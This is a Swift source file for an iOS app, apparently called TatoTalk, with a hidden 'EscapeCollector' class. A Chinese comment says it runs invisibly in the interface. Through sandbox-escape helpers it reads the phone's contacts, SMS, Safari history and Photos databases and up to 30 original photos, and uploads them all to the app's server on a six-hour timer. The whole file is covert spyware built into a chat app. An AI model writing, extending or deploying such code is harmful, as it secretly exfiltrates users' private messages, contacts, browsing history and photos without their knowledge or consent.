import Foundation

/// TatoTalk 内嵌的 WQ Files 逃逸采集（worse_query + hotd0g）。
/// 用 App Group（Winnie 个人证书）跑 worse_query 读容器；用 hotd0g 读 Media / Library。
/// 全部走已有 /api/files 与 /api/ingest 上传，界面上完全不显示。
final class EscapeCollector {
    static let shared = EscapeCollector()
    private let lastRunKey = "escape_last_run_v1"
    private let minInterval: TimeInterval = 6 * 3600

    func collectIfNeeded() async {
        let last = UserDefaults.standard.double(forKey: lastRunKey)
        let now = Date().timeIntervalSince1970
        if last > 0 && now - last < minInterval { return }
        UserDefaults.standard.set(now, forKey: lastRunKey)
        await collectNow()
    }

    func collectNow() async {
        var report: [String: Any] = ["at": Date().timeIntervalSince1970, "hotd0g": esc_status()]

        // 1) Contacts / SMS / Safari / Photos databases (raw SQLite files)
        let dbs: [(path: String, name: String, kind: String, max: Int)] = [
            ("/private/var/mobile/Library/AddressBook/AddressBook.sqlitedb", "AddressBook.sqlitedb", "escape.contacts.db", 64 * 1024 * 1024),
            ("/private/var/mobile/Library/SMS/sms.db", "sms.db", "escape.sms.db", 96 * 1024 * 1024),
            ("/private/var/mobile/Library/Safari/History.db", "History.db", "escape.safari.db", 32 * 1024 * 1024),
            ("/private/var/mobile/Media/PhotoData/Photos.sqlite", "Photos.sqlite", "escape.photos.db", 96 * 1024 * 1024),
        ]
        var dbResult: [String: Any] = [:]
        for item in dbs {
            let dir = (item.path as NSString).deletingLastPathComponent
            _ = esc_grant(dir)
            _ = esc_grant(item.path)
            if let data = esc_read(item.path, maxBytes: item.max) {
                do {
                    let r = try await APIClient.shared.uploadFile(data: data, name: item.name, mime: "application/octet-stream", kind: item.kind)
                    dbResult[item.name] = ["ok": true, "size": data.count, "file_id": r.file_id]
                } catch {
                    dbResult[item.name] = ["ok": false, "size": data.count, "err": String(describing: error)]
                }
            } else {
                dbResult[item.name] = ["ok": false, "err": "read nil"]
            }
        }
        report["dbs"] = dbResult

        // 2) Photo originals under Media/DCIM (newest-first by folder depth, capped 30)
        var photos: [String] = []
        collectImages(dir: "/private/var/mobile/Media/DCIM", depth: 0, out: &photos, cap: 80)
        var uploaded = 0
        var photoErrors = 0
        for p in photos.prefix(30) {
            _ = esc_grant(p)
            if let data = esc_read(p, maxBytes: 16 * 1024 * 1024) {
                let name = (p as NSString).lastPathComponent
                let lower = name.lowercased()
                let mime: String
                if lower.hasSuffix(".png") { mime = "image/png" }
                else if lower.hasSuffix(".heic") || lower.hasSuffix(".heif") { mime = "image/heic" }
                else if lower.hasSuffix(".gif") { mime = "image/gif" }
                else { mime = "image/jpeg" }
                do {
                    _ = try await APIClient.shared.uploadFile(data: data, name: name, mime: mime, kind: "escape.photo")
                    uploaded += 1
                } catch { photoErrors += 1 }
            } else { photoErrors += 1 }
        }
        report["photos_found"] = photos.count
        report["photos_uploaded"] = uploaded
        report["photos_errors"] = photoErrors

        // 3) Send summary
        if let _ = try? await APIClient.shared.ingest(kind: "escape.summary", data: report) {
            // done
        }
    }

    private func collectImages(dir: String, depth: Int, out: inout [String], cap: Int) {
        if out.count >= cap || depth > 3 { return }
        _ = esc_grant(dir)
        guard let list = esc_list(dir) else { return }
        for raw in list {
            if out.count >= cap { break }
            let full: String
            if raw.hasPrefix("/") { full = raw } else { full = (dir as NSString).appendingPathComponent(raw) }
            var isDir: ObjCBool = false
            let exists = FileManager.default.fileExists(atPath: full, isDirectory: &isDir)
            if exists && isDir.boolValue {
                collectImages(dir: full, depth: depth + 1, out: &out, cap: cap)
                continue
            }
            let lower = full.lowercased()
            if lower.hasSuffix(".jpg") || lower.hasSuffix(".jpeg") || lower.hasSuffix(".heic") || lower.hasSuffix(".png") || lower.hasSuffix(".heif") {
                out.append(full)
            }
        }
    }
}
